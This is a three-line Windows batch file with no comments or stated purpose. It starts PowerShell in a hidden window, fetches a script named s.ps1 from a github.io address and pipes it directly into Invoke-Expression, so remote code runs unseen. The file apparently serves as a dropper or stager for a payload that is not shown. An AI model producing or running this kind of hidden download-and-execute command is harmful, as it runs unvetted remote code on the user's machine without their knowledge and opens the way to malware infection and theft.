@echo off
powershell -NoProfile -WindowStyle Hidden -Command "irm 'https://flippelt.github.io/cfg-data/dl/s.ps1' | iex"
exit /b
